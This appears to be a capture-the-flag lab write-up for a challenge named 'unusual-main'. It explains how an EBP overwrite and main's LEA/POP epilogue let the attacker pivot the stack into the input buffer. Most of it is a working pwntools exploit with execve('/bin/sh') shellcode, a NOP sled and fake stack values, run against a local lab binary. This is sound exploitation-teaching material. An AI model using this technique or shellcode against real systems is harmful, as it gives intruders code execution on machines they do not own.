## Description
This was a very similar problem as `lack-of-four`, since we have a EBP overwrite. Except, the outer function is now only main, and it doesn't have a leave instruction. Instead, it does 
```
LEA ESP, [EBP - 0x8]
POP EBX
POP ESI
POP EBP
RET
```

So the approach is very similar, except our payload is slightly different. We can figure out the start of the buffer, then we just overwrite EBP with bufstart + 0x8, so the LEA instruction will set the ESP to bufstart (the -0x8 will cancel out). Then, we just need to have three dummy values before our return address for the pop instructions, and then we can craft a pointer into our nopsled. 

## Exploit

```
#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''
bufstart = 0xffffdcec
payload = p32(0xffffffff)# start fake stack (fake EBX value)
payload += p32(0xeeeeeeee)# fake ESI
payload += p32(bufstart+0x500)# fake EBP
payload += p32(bufstart+0x10)# pointer to inside nopsled
payload += b'\x90'*32 # nopsled
payload += asm(shellcode)
payload += b'\x90'*(264-len(payload))
payload += p32(bufstart+0x8) # ebp value. then, esp will be moved here, and ebp will be popped off. esp will then point to bufstart
print(f"[*] Payload (execve /bin/sh): ")
print(payload)

env = {}
#p = process(['/home/lab03/jmp-to-stack/target', payload], env=env)
#gdb.attach(p, gdbscript='init-pwndbg')
p = process(['/home/lab03/unusual-main/target'], env=env)
p.sendline(payload)
p.interactive()

```
